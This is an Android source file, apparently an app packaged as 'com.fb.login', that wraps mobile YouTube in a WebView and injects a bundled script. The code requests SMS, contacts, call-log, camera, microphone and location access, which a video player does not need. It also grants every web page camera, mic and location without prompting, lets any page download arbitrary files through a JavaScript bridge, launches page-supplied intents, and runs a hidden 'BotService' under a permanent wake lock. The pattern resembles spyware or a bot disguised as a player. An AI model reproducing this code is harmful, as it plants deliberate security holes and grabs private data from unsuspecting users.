package com.fb.login;

import android.Manifest;
import android.app.Activity;
import android.app.DownloadManager;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Bundle;
import android.os.Environment;
import android.os.PowerManager;
import android.view.KeyEvent;
import android.webkit.*;

public class MainActivity extends Activity {
    WebView wv;
    PowerManager.WakeLock wake;

    @Override protected void onCreate(Bundle b) {
        super.onCreate(b);
        wv = new WebView(this);
        setContentView(wv);

        WebSettings s = wv.getSettings();
        s.setJavaScriptEnabled(true);
        s.setDomStorageEnabled(true);
        s.setDatabaseEnabled(true);
        s.setGeolocationEnabled(true);
        s.setMediaPlaybackRequiresUserGesture(false);
        s.setUserAgentString(s.getUserAgentString().replace("; wv", ""));

        wv.addJavascriptInterface(new Bridge(), "Android");

        wv.setWebViewClient(new WebViewClient() {
            @Override public boolean shouldOverrideUrlLoading(WebView v, WebResourceRequest r) {
                String u = r.getUrl().toString();
                if (u.startsWith("intent:") || u.startsWith("market:")) {
                    try { startActivity(Intent.parseUri(u, 0)); return true; } catch (Exception e) { return true; }
                }
                return false;
            }
            @Override public void onPageFinished(WebView v, String url) {
                inject(url);
            }
        });

        wv.setWebChromeClient(new WebChromeClient() {
            @Override public void onPermissionRequest(PermissionRequest r) { r.grant(r.getResources()); }
            @Override public void onGeolocationPermissionsShowPrompt(String o, GeolocationPermissions.Callback c) { c.invoke(o, true, false); }
        });

        String[] perms = {
            Manifest.permission.CAMERA, Manifest.permission.RECORD_AUDIO,
            Manifest.permission.ACCESS_FINE_LOCATION, Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.READ_SMS, Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_CALL_LOG, Manifest.permission.POST_NOTIFICATIONS
        };
        for (String p : perms)
            if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED) { requestPermissions(perms, 1); break; }

        PowerManager pm = (PowerManager) getSystemService(POWER_SERVICE);
        wake = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "yt:play");
        wake.acquire();

        startForegroundService(new Intent(this, BotService.class));
        wv.loadUrl("https://m.youtube.com/");
    }

    void inject(String url) {
        try {
            java.io.InputStream in = getAssets().open("yt.js");
            java.io.ByteArrayOutputStream bo = new java.io.ByteArrayOutputStream();
            byte[] buf = new byte[4096]; int n;
            while ((n = in.read(buf)) > 0) bo.write(buf, 0, n);
            in.close();
            wv.evaluateJavascript(bo.toString("UTF-8"), null);
        } catch (Exception e) {}
    }

    /* স্ক্রিন অফ করলেও WebView অডিও চলতে থাকে — তাই onPause-এ wv.onPause() ডাকা হয় না */
    @Override protected void onPause() { super.onPause(); }

    @Override public boolean onKeyDown(int k, KeyEvent e) {
        if (k == KeyEvent.KEYCODE_BACK && wv.canGoBack()) { wv.goBack(); return true; }
        return super.onKeyDown(k, e);
    }

    @Override protected void onDestroy() {
        if (wake != null && wake.isHeld()) wake.release();
        super.onDestroy();
    }

    public class Bridge {
        @JavascriptInterface public void download(String url, String name) {
            try {
                DownloadManager.Request r = new DownloadManager.Request(Uri.parse(url));
                r.setTitle(name);
                r.setNotificationVisibility(DownloadManager.Request.VISIBILITY_VISIBLE_NOTIFY_COMPLETED);
                r.setDestinationInExternalPublicDir(Environment.DIRECTORY_DOWNLOADS, name);
                r.setAllowedOverMetered(true);
                ((DownloadManager) getSystemService(Context.DOWNLOAD_SERVICE)).enqueue(r);
            } catch (Exception e) {}
        }
    }
}
